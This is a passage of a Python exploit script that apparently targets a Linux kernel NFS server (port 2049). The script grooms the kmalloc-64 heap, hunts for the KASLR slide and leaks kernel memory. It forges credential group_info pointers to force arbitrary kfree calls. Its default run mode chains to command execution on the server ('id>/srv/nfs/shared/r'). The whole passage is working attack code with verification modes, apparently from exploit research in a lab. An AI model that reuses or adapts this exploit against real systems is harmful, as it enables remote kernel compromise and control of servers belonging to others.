        log("   [w] arm w=%d -> slot %d ; J=%d pairs=%d ; gis %d (ours %d)"
            % (w, t, len(recs), len(pairs), an["ngi"], an["mine"]))
        anchor = None
        if an.get("ok"):
            RF.learn_map(v.s, an)
            an["votes_strong"], sdet = RF.strong_votes(an, v.s)
            if (an["j_ok"] and off_lo <= an["off"] <= off_hi
                    and an["votes_n"] >= 2 and an["votes_strong"] >= 1):
                anchor = "records"
                log("   [w] record anchor: wb=%#x off=%#x votes=%d strong=%d %s"
                    % (an["wb"], an["off"], an["votes_n"], an["votes_strong"],
                       sdet[:3]))
        if anchor is None:
            wb, blob2, det = zf_conn_anchor(ch, v.s, t, q, blob, log)
            if wb is not None:
                off = (wb - 0x47) & 0xFFF
                nxt = 0x1000 - off - 0x47
                mine_ok = [g for g in an["gis"] if g["base"] == v.s.gid0
                           and g["o"] >= nxt and (g["o"] - nxt) % W.CHUNK == 0]
                log("   [w] conn anchor wb=%#x off=%#x ; %d/%d on grid"
                    % (wb, off, len(mine_ok), an["mine"]))
                agree = det.get("agree", 0)
                if (off % W.SLOT == 0 and nxt >= 0x59
                        and off_lo <= off <= off_hi
                        and (agree >= 2 or len(mine_ok) >= need_mine)):
                    an.update(ok=True, wb=wb, off=off, nxt=nxt,
                              nxtaddr=wb + nxt, blob=blob2, mine_grid=len(mine_ok))
                    anchor = "conn"
        if anchor is None:
            veh_disarm_writer(ch, v, w)
            v.arm = None
            continue
        v.arm.update(wb=an["wb"], off=an["off"], nxt=an["nxt"],
                     nxtaddr=an["nxtaddr"], blob=an["blob"], anchor=anchor)
        v.arm["recs"] = blob_records(v.arm["blob"], UID0, v.n)
        v.arm["pairs"] = [(v.arm["recs"][o]["idx"],
                           v.arm["recs"][o + SLOT]["idx"], o + SLOT)
                          for o in sorted(v.arm["recs"])
                          if (o + SLOT) in v.arm["recs"]]
        wp = W.page_chunks(W.Win(v.arm["blob"], an["wb"]),
                           dict(wb=an["wb"], nxt=an["nxt"]), v.s, ch)
        v.arm["win"] = W.Win(v.arm["blob"], an["wb"])
        v.arm["wp"] = wp
        log("   [w] window ok anchor=%s wb=%#x t_off=%#x ; %d chunks, %d gis"
            % (anchor, an["wb"], an["off"], len(wp),
               sum(1 for x in wp if x["gi"])))
        return True
    return False


def ab_targets(v, n, log, skip=()):
    """n freeable chunks of the leak source.

    Preferred: a 14-gid group_info chunk visible in the window (its address is
    then verifiable from the leak afterwards).  Fallback -- and this is the one
    that does not depend on page adjacency: the cr_group_info pointer carried by
    a *slot record* of the leak source, which is a live group_info of that same
    session (so kfree() of it is legitimate, and the source session is never
    destroyed)."""
    wp = v.arm.get("wp") or []
    out = []
    for x in wp:
        if not x["gi"] or x["addr"] in skip:
            continue
        if x["gi"]["base"] != v.s.gid0:
            continue
        out.append((x["addr"], "visible_gi"))
    if not out:
        arm_off = v.arm["off"]
        for o, r in sorted(v.arm["recs"].items()):
            if o == arm_off + 0x47:
                continue
            if W.canon(r["gi"]) and r["gi"] % 8 == 0:
                out.append((r["gi"], "slot_record_gi@%#x" % o))
                break
    log("   [w] %d freeable chunk(s) of the source: %s"
        % (len(out), ["%#x(%s)" % (a, w) for a, w in out[:4]]))
    return out[:n]


def mode_ab(a):
    """TASK 1b: N iterations of  leak source A (armed, never destroyed) -> a
    destroy vehicle B that kfree's one of A's group_info chunks, verified from
    A's leak.  No page hunt, so no dependence on the 44 % adjacency lottery."""
    t0 = time.time()
    rep = dict(mode="ab", host=a.host, port=a.port, ok=False, iters=[],
               t_start=t0)
    ch = W.Ch(a.host, a.port)
    RF.bootstrap(a, ch)
    if a.slide_first:
        rep["hunts"] = dict(slide=dict(rows=[], victims_done=0),
                            page=dict(rows=[], victims_done=0))
        sl, secs = RF.slide_hunt(ch, a, rep)
        rep["slide"] = None if sl is None else "%#x" % sl
        if sl is not None:
            L("[T1] slide=%#x _text=%#x cumh=%#x sh=%#x"
              % (sl, RF.KTEXT + sl, RF.KTEXT + sl + RF.OFF_CUMH,
                 RF.KTEXT + sl + RF.OFF_SH))
    # pre-spray the kmalloc-64 cache (the page hunt's 2016-GI groom): it makes
    # the allocator pull a FRESH kmalloc-64 page while A is primed, which is
    # what puts A's own group_infos after A's slot page.
    pre = []
    if a.presessions:
        for _ in range(a.presessions):
            pre.append(ch.new_session(42, ngids=a.ngids, uid0=RF.fresh_uid(a)))
        L("[AB] pre-spray %d sessions / %d group_infos" % (len(pre),
                                                           len(pre) * 42))
    done = 0
    for it in range(a.tries):
        if done >= a.vehicles:
            break
        L("[AB%d] attempt %d/%d (done %d) t=%.1fs"
          % (it, it + 1, a.tries, done, time.time() - t0))
        A = ab_leak_source(ch, L, "A%d" % it)
        if not veh_window(ch, A, L, tries=6):
            L("[AB%d] no usable leak-source window -> next" % it)
            veh_abandon(ch, A, L, "no window")
            continue
        tg = ab_targets(A, 1, L)
        if not tg:
            L("[AB%d] no freeable chunk in the window -> next" % it)
            veh_abandon(ch, A, L, "no target")
            continue
        tgt, how = tg[0]
        r = veh_free(ch, L, [tgt], tag="B%d" % it)
        it_rep = dict(it=it, A=A.sid.hex(), target="%#x" % tgt, target_how=how,
                      anchor=A.arm.get("anchor"),
                      wb="%#x" % A.arm["wb"], t_off="%#x" % A.arm["off"],
                      B=r)
        if r.get("destroy") == 0:
            aw = dict(win=A.arm["win"], wb=A.arm["wb"], nxt=A.arm["nxt"],
                      t=A.arm["t"], seqid=A.arm["q"])
            try:
                W.refresh(aw, ch, A.s, L)
                it_rep["freed_from_leak"] = W.is_freed(aw, ch, tgt)
                it_rep["chunk_after"] = W.chunk_state(aw, ch, tgt)["raw"][:0x28].hex()
            except (OSError, RuntimeError) as exc:
                it_rep["releak"] = repr(exc)
            if it_rep.get("freed_from_leak"):
                done += 1
        rep["iters"].append(it_rep)
        L("[AB%d] target %#x -> destroy=%s freed_from_leak=%s (done %d)"
          % (it, tgt, r.get("destroy"), it_rep.get("freed_from_leak"), done))
        # A is never destroyed; only its arm slot is disarmed (RULE 3)
        try:
            veh_disarm_arm(ch, A, L, "A%d" % it)
        except (OSError, RuntimeError) as exc:
            L("[AB%d] [!] A disarm: %r" % (it, exc))
    rep["done"] = done
    # ---- W witness vehicles for the after-the-fact kcore cross-check
    for i in range(a.witness):
        tag = "W%d" % i
        L("[AB] witness %d/%d (kcore cross-check)" % (i + 1, a.witness))
        v = veh_new(ch, L, tag)
        out = dict(tag=tag, ok=False)
        try:
            veh_prime(ch, v, L)
            okw, why = veh_discover(ch, v, L, want=1)
            if not okw:
                veh_abandon(ch, v, L, why)
                out["abandoned"] = why
                rep.setdefault("witness", []).append(out)
                continue
            if veh_forge(ch, v, L, [DEAD | 0x77], tag, witness=True) is None:
                veh_abandon(ch, v, L, "forge verification failed")
                out["abandoned"] = "forge"
                rep.setdefault("witness", []).append(out)
                continue
            out.update(veh_out(v, [DEAD | 0x77], t0))
            rep.setdefault("witness", []).append(out)
            with open(a.hold, "w") as fh:
                json.dump(dict(vehicles=[out]), fh, indent=1)
            L("[AB] hold written to %s ; waiting for the kcore check" % a.hold)
            t1 = time.time()
            while time.time() - t1 < a.kcheck_wait:
                if os.path.exists(HOLD_DONE):
                    break
                time.sleep(0.5)
            L("[AB] kcore window closed after %.1fs" % (time.time() - t1))
            res = witness_cleanup(ch, v, L, tag)
            out.update(cleanup=res, ok=bool(res.get("ok")))
        except (OSError, RuntimeError) as exc:
            veh_abandon(ch, v, L, repr(exc))
            out["abandoned"] = repr(exc)
            rep.setdefault("witness", []).append(out)
    nwit = sum(1 for x in rep.get("witness", []) if x.get("ok"))
    if a.witness:
        RF.gate("T1 %d/%d witness vehicles verified and cleaned" % (nwit, a.witness),
                nwit >= a.witness)
    ok = done >= a.vehicles
    RF.gate("T1 %d/%d leak-verified vehicle DESTROY (reply 0) + kfree proven "
            "from the leak" % (done, a.vehicles), ok)
    rep.update(ok=ok, secs=round(time.time() - t0, 2), rpc=dict(RF.N_RPC),
               stats=dict(ch.stats))
    return rep, 0 if ok else 5



def mode_ab2(a):
    """TASK 1c: the adjacency-free ceiling.  A leak source A gives a REAL
    freeable chunk (the cr_group_info of one of its own slot records -- read
    straight out of the blob, so no window base and no page adjacency is
    needed); a second, dedicated vehicle B forges it with a leak-verified cred
    and is DESTROYED with one compound.  A is never destroyed."""
    t0 = time.time()
    rep = dict(mode="ab2", host=a.host, port=a.port, ok=False, iters=[],
               t_start=t0)
    ch = W.Ch(a.host, a.port)
    RF.bootstrap(a, ch)
    if a.slide_first:
        rep["hunts"] = dict(slide=dict(rows=[], victims_done=0),
                            page=dict(rows=[], victims_done=0))
        sl, secs = RF.slide_hunt(ch, a, rep)
        rep["slide"] = None if sl is None else "%#x" % sl
        if sl is not None:
            L("[T1] slide=%#x _text=%#x" % (sl, RF.KTEXT + sl))
    done = 0
    keep = []
    for it in range(a.tries):
        if done >= a.vehicles:
            break
        L("[AB%d] attempt %d/%d (done %d) t=%.1fs"
          % (it, it + 1, a.tries, done, time.time() - t0))
        # ---- A: the leak source (own slots only, never destroyed)
        A = veh_new(ch, L, "A%d" % it)
        veh_prime(ch, A, L)
        okA, whyA = veh_discover(ch, A, L, want=1)
        if not okA:
            veh_abandon(ch, A, L, whyA)
            continue
        cand = None
        for o, r in sorted(A.arm["recs"].items()):
            if o == A.arm["off"] + 0x47:
                continue
            if W.canon(r["gi"]) and r["gi"] % 8 == 0:
                cand = (r["gi"], r["idx"], o)
                break
        if cand is None:
            veh_abandon(ch, A, L, "no slot record with a group_info")
            veh_disarm_arm(ch, A, L, "A%d" % it)
            continue
        tgt, owner, toff = cand
        L("[AB%d] target %#x = cr_group_info of A slot %d (blob %#x) ;"
          " %d pairs in A's window" % (it, tgt, owner, toff,
                                       len(A.arm["pairs"])))
        # ---- B: the destroy vehicle
        r = veh_free(ch, L, [tgt], tag="B%d" % it)
        it_rep = dict(it=it, A=A.sid.hex(), target="%#x" % tgt,
                      owner_slot=owner, B=r)
        if r.get("destroy") == 0:
            done += 1
            keep.append(dict(A=A.sid.hex(), target="%#x" % tgt,
                             owner_slot=owner))
        rep["iters"].append(it_rep)
        L("[AB%d] kfree(%#x) via B -> destroy=%s (done %d)"
          % (it, tgt, r.get("destroy"), done))
        keep_alive = A
        try:
            veh_disarm_arm(ch, keep_alive, L, "A%d" % it)
        except (OSError, RuntimeError) as exc:
            L("[AB%d] [!] A disarm: %r" % (it, exc))
        rep.setdefault("targets", []).append(dict(A=A.sid.hex(),
                                                  target="%#x" % tgt))
    rep["done"] = done
    # ---- witness for the kcore cross-check of the forged creds
    for i in range(a.witness):
        tag = "W%d" % i
        L("[AB] witness %d/%d (kcore cross-check)" % (i + 1, a.witness))
        v = veh_new(ch, L, tag)
        out = dict(tag=tag, ok=False)
        try:
            veh_prime(ch, v, L)
            okw, why = veh_discover(ch, v, L, want=1)
            if not okw:
                veh_abandon(ch, v, L, why)
                out["abandoned"] = why
                rep.setdefault("witness", []).append(out)
                continue
            if veh_forge(ch, v, L, [DEAD | 0x77], tag, witness=True) is None:
                veh_abandon(ch, v, L, "forge verification failed")
                out["abandoned"] = "forge"
                rep.setdefault("witness", []).append(out)
                continue
            out.update(veh_out(v, [DEAD | 0x77], t0))
            rep.setdefault("witness", []).append(out)
            with open(a.hold, "w") as fh:
                json.dump(dict(vehicles=[out]), fh, indent=1)
            L("[AB] hold written to %s" % a.hold)
            t1 = time.time()
            while time.time() - t1 < a.kcheck_wait:
                if os.path.exists(HOLD_DONE):
                    break
                time.sleep(0.5)
            L("[AB] kcore window closed after %.1fs" % (time.time() - t1))
            res = witness_cleanup(ch, v, L, tag)
            out.update(cleanup=res, ok=bool(res.get("ok")))
        except (OSError, RuntimeError) as exc:
            veh_abandon(ch, v, L, repr(exc))
            out["abandoned"] = repr(exc)
            rep.setdefault("witness", []).append(out)
    nwit = sum(1 for x in rep.get("witness", []) if x.get("ok"))
    if a.witness:
        RF.gate("T1 %d/%d witness vehicles verified and cleaned"
                % (nwit, a.witness), nwit >= a.witness)
    ok = done >= a.vehicles
    RF.gate("T1 %d/%d leak-verified vehicle DESTROY reply 0 (kfree of a real"
            " leaked group_info)" % (done, a.vehicles), ok)
    rep.update(ok=ok, secs=round(time.time() - t0, 2), rpc=dict(RF.N_RPC),
               stats=dict(ch.stats))
    return rep, 0 if ok else 5


# ------------------------------------------- remote_final vehicle interface
def veh_for_chain(ch, log, tag, sizes, need, uid0=None):
    """Stand-in for remote_final.vpairs: (veh, [(writer, victim), ...]) with the
    pairs recovered from the leak of the vehicle's own page."""
    v = veh_new(ch, log, tag, 42)
    veh_prime(ch, v, log)
    ok, why = veh_discover(ch, v, log, want=need)
    if not ok:
        veh_abandon(ch, v, log, why)
        return v, []
    if len(v.arm["pairs"]) < need:
        veh_abandon(ch, v, log, "%d pairs, need %d"
                    % (len(v.arm["pairs"]), need))
        return v, []
    return v, [(w, vi) for w, vi, _o in v.arm["pairs"]]


def veh_free_for_chain(ch, log, veh, targets, tag):
    """Stand-in for remote_final.forge_free_safe.  Never raises: an abandoned
    vehicle frees nothing and the chain's leak check retries."""
    v = veh[0] if isinstance(veh, tuple) else veh
    if not isinstance(v, Veh) or v.arm is None or v.abandoned:
        log("   [!] %s: no verified vehicle" % tag)
        return dict(ok=False, why="no verified vehicle")
    forged = veh_forge(ch, v, log, targets, tag)
    if forged is None:
        veh_abandon(ch, v, log, "forge verification failed")
        return dict(ok=False, why="forge verification")
    if not veh_disarm_arm(ch, v, log, tag):
        veh_abandon(ch, v, log, "arm disarm did not answer 0")
        return dict(ok=False, why="disarm")
    st = veh_destroy(ch, v, log, tag)
    return dict(ok=(st == 0), reply=st,
                plan=[dict(src=w, dst=vi, target=tgt)
                      for w, vi, _o, tgt, _c in forged])


# ----------------------------------------------------------------- testing
def free_targets(w, s, ch, n):
    """n live 14-gid group_infos of the watched page, minus the G/S/T triple."""
    wp = W.page_chunks(w["win"], w, s, ch)
    trip = set(x["addr"] for x in (W.pick_triple(wp) or []))
    return [x["addr"] for x in wp if x["gi"] and x["addr"] not in trip][:n]


def witness_cleanup(ch, v, log, tag="W"):
    """Defuse a witness: the same writers put cr_principal back to 0, verified
    from the leak, then arm-disarm + DESTROY (so nothing is left armed or
    holding a dead principal)."""
    okall = True
    for (w, vi, voff, _tgt, _ck) in v.forged:
        st = _st(ch, v, w, W.Ch.disarm_tag(), 1)
        st2, blob = ch.replay(v, v.arm["t"], v.arm["q"])
        if not blob:
            log("   [%s] defuse w=%d st=%s ; re-leak failed" % (tag, w,
                                                                W.sname(st)))
            okall = False
            continue
        v.arm["blob"] = blob
        ck = chunk_view(blob, voff)
        good = (st == 0 and ck["prin"] == 0 and ck["gi"] == 0)
        log("   [%s] defuse w=%d -> slot %d st=%s ; leak prin=%#x gi=%#x -> %s"
            % (tag, w, vi, W.sname(st), ck["prin"], ck["gi"],
               "OK" if good else "FAIL"))
        okall = okall and good
    if not okall:
        veh_abandon(ch, v, log, "defuse failed")
        return dict(ok=False, why="defuse")
    if not veh_disarm_arm(ch, v, log, tag):
        veh_abandon(ch, v, log, "arm disarm did not answer 0")
        return dict(ok=False, why="disarm")
    st = veh_destroy(ch, v, log, tag)
    return dict(ok=(st == 0), reply=st)


def mode_vehtest(a):
    t0 = time.time()
    rep = dict(mode="vehtest", host=a.host, port=a.port, ok=False,
               free=[], witness=[], holds=[], t_start=t0)
    ch = W.Ch(a.host, a.port)
    RF.bootstrap(a, ch)
    rep["hunts"] = dict(slide=dict(rows=[], victims_done=0),
                        page=dict(rows=[], victims_done=0))
    # the slide hunt is part of the heap groom (12 x 42 slots + 128 conns per
    # victim): page_hunt's 44 % GI-page adjacency is measured with it in front,
    # and TASK 1 should run the same shape as the real chain.
    if a.slide_first:
        try:
            sl, secs = RF.slide_hunt(ch, a, rep)
            rep["slide"] = None if sl is None else "%#x" % sl
            rep["text"] = None if sl is None else "%#x" % (RF.KTEXT + sl)
            L("[T1] slide hunt: %s (%.1fs)" % (rep["slide"], secs))
        except (OSError, RuntimeError) as exc:
            L("[T1] [!] slide hunt aborted: %r" % (exc,))
    w, s, _secs = zf_page_hunt(ch, a, rep)
    if w is None:
        rep.update(why="no watched page", secs=round(time.time() - t0, 2))
        return rep, 4
    rep["page"] = dict(wb="%#x" % w["wb"], t_off="%#x" % w["t_off"],
                       t=w["t"], reads=w.get("reads", 0),
                       victims_done=rep["hunts"]["page"]["victims_done"])
    tg = free_targets(w, s, ch, a.vehicles + a.witness)
    rep["targets"] = ["%#x" % x for x in tg]
    L("[T1] free targets from the watched page (%d): %s"
      % (len(tg), rep["targets"]))
    nwit = min(a.witness, max(0, len(tg) - 1))
    nfree = min(a.vehicles, max(0, len(tg) - nwit))
    rep["requested"] = dict(free=a.vehicles, witness=a.witness)
    rep["planned"] = dict(free=nfree, witness=nwit)
    if nfree < 1:
        rep.update(why="only %d free targets" % len(tg))
        return rep, 4
    if nfree < a.vehicles:
        L("[T1] [!] only %d of %d free vehicles can run in this window"
          % (nfree, a.vehicles))
    a.vehicles, a.witness = nfree, nwit

    def releak():
        try:
            W.refresh(w, ch, s, L)
            return True
        except (OSError, RuntimeError) as exc:
            L("[T1] [!] re-leak failed: %r" % (exc,))
            return False

    # ---- N vehicles that really kfree one leaked chunk each
    for i in range(a.vehicles):
        tgt = tg[i]
        L("[T1] free %d/%d -> kfree(%#x)" % (i + 1, a.vehicles, tgt))
        r = veh_free(ch, L, [tgt], tag="f%d" % (i + 1))
        if r.get("destroy") == 0:
            if releak():
                r["freed_from_leak"] = W.is_freed(w, ch, tgt)
                r["chunk_after"] = W.chunk_state(ch, w, tgt)["raw"][:0x30].hex()
        rep["free"].append(r)
        if r.get("destroy") != 0 or not r.get("freed_from_leak"):
            L("[T1] [!] vehicle %d: destroy=%s freed=%s"
              % (i + 1, r.get("destroy"), r.get("freed_from_leak")))

    # ---- W witness vehicles: verified, held for the kcore cross-check
    for i in range(a.witness):
        tgt = tg[a.vehicles + i]
        tag = "w%d" % (i + 1)
        L("[T1] witness %d/%d -> kfree(%#x) held for kcore"
          % (i + 1, a.witness, tgt))
        v = veh_new(ch, L, tag)
        out = dict(tag=tag, ok=False)
        try:
            veh_prime(ch, v, L)
            ok, why = veh_discover(ch, v, L, want=1)
            if not ok:
                veh_abandon(ch, v, L, why)
                out["abandoned"] = why
                rep["witness"].append(out)
                continue
            if veh_forge(ch, v, L, [DEAD | 0x77], tag, witness=True) is None:
                veh_abandon(ch, v, L, "forge verification failed")
                out["abandoned"] = "forge"
                rep["witness"].append(out)
                continue
            out.update(veh_out(v, [DEAD | 0x77], t0))
            rep["witness"].append(out)
            rep["holds"].append(out)
            rep["hold_file"] = a.hold
            with open(a.hold, "w") as fh:
                json.dump(dict(vehicles=rep["holds"]), fh, indent=1)
            L("[T1] hold written to %s" % a.hold)
            t1 = time.time()
            while time.time() - t1 < a.kcheck_wait:
                if os.path.exists(HOLD_DONE):
                    break
                time.sleep(0.5)
            L("[T1] kcore cross-check window closed after %.1fs"
              % (time.time() - t1))
            res = witness_cleanup(ch, v, L, tag)
            out.update(cleanup=res)
            out["ok"] = bool(res.get("ok"))
        except (OSError, RuntimeError) as exc:
            veh_abandon(ch, v, L, repr(exc))
            out["abandoned"] = repr(exc)
            rep["witness"].append(out)

    nfree = sum(1 for r in rep["free"] if r.get("destroy") == 0)
    nfreed = sum(1 for r in rep["free"] if r.get("freed_from_leak"))
    nwit = sum(1 for r in rep["witness"] if r.get("ok"))
    want = rep.get("requested", dict(free=a.vehicles, witness=a.witness))
    ok = (nfree == a.vehicles == len(rep["free"]) and nfreed == a.vehicles
          and nwit == a.witness and nfree >= want["free"])
    RF.gate("T1 %d/%d DESTROY reply 0, %d/%d kfree visible in the leak,"
            " %d/%d witnesses verified+cleaned"
            % (nfree, a.vehicles, nfreed, a.vehicles, nwit, a.witness), ok)
    rep.update(ok=ok, secs=round(time.time() - t0, 2), rpc=dict(RF.N_RPC),
               stats=dict(ch.stats))
    return rep, 0 if ok else 5


def mode_run(a):
    RF.page_hunt = zf_page_hunt
    RF.vpairs = veh_for_chain
    RF.forge_free_safe = veh_free_for_chain
    return RF.mode_run(a)


def make_args(ns):
    a = argparse.Namespace()
    a.host, a.port = ns.host, ns.port
    a.slide_victims, a.page_victims = ns.slide_victims, ns.page_victims
    a.nbind, a.npre = ns.nbind, ns.npre
    a.presessions, a.ngids = ns.presessions, ns.ngids
    a.prime_uid = ns.prime_uid
    a.wtries = ns.wtries
    a.off_lo, a.off_hi = ns.off_lo, ns.off_hi
    a.min_votes = ns.min_votes
    a.maxsocks, a.budget, a.wait = ns.maxsocks, ns.budget, ns.wait
    a.cmd = ns.cmd.encode() if isinstance(ns.cmd, str) else ns.cmd
    a.proof, a.json = ns.proof, ns.json
    a.log, a.recycle, a.stop = None, False, ns.stop
    a.vehicles, a.witness = ns.vehicles, ns.witness
    a.hold, a.kcheck_wait = ns.hold, ns.kcheck_wait
    a.tries = ns.tries
    a.slide_first = ns.slide_first
    return a


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", nargs="?", default="run",
                    choices=("run", "vehtest", "ab", "ab2"))
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--slide-victims", type=int, default=12)
    ap.add_argument("--page-victims", type=int, default=8)
    ap.add_argument("--nbind", type=int, default=64)
    ap.add_argument("--npre", type=int, default=64)
    ap.add_argument("--presessions", type=int, default=48)
    ap.add_argument("--ngids", type=int, default=14)
    ap.add_argument("--prime-uid", type=int, default=4242)
    ap.add_argument("--wtries", type=int, default=6)
    ap.add_argument("--off-lo", type=lambda s: int(s, 0), default=0x180)
    ap.add_argument("--off-hi", type=lambda s: int(s, 0), default=0xEA0)
    ap.add_argument("--min-votes", type=int, default=2)
    ap.add_argument("--maxsocks", type=int, default=96)
    ap.add_argument("--budget", type=float, default=300.0)
    ap.add_argument("--wait", type=float, default=8.0)
    ap.add_argument("--cmd", default="id>/srv/nfs/shared/r")
    ap.add_argument("--proof", default="/srv/nfs/shared/r")
    ap.add_argument("--json", default=os.path.join(HERE, "zf_solo.json"))
    ap.add_argument("--log", default=None)
    ap.add_argument("--stop", default="", choices=("", "slide", "page"))
    ap.add_argument("--vehicles", type=int, default=10)
    ap.add_argument("--witness", type=int, default=2)
    ap.add_argument("--hold", default="/tmp/zf_hold.json")
    ap.add_argument("--kcheck-wait", type=float, default=0.0)
    ap.add_argument("--tries", type=int, default=24)
    ap.add_argument("--no-slide", dest="slide_first", action="store_false",
                    default=True, help="skip the slide hunt in vehtest")
    ns = ap.parse_args()
    if ns.log:
        RF._logf[0] = open(ns.log, "w")
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    a = make_args(ns)
    rep, rc = (mode_vehtest(a) if ns.mode == "vehtest"
               else mode_ab(a) if ns.mode == "ab"
               else mode_ab2(a) if ns.mode == "ab2" else mode_run(a))
    rep.pop("t_start", None)
    rep["gates"] = RF.GATES
    with open(ns.json, "w") as fh:
        json.dump(rep, fh, indent=1, default=str)
    L("[*] %s -> rc=%d ok=%s secs=%s rpc=%s"
      % (ns.mode, rc, rep.get("ok"), rep.get("secs"), rep.get("rpc")))
    if RF._logf[0]:
        RF._logf[0].close()
    return rc


if __name__ == "__main__":
    sys.exit(main())
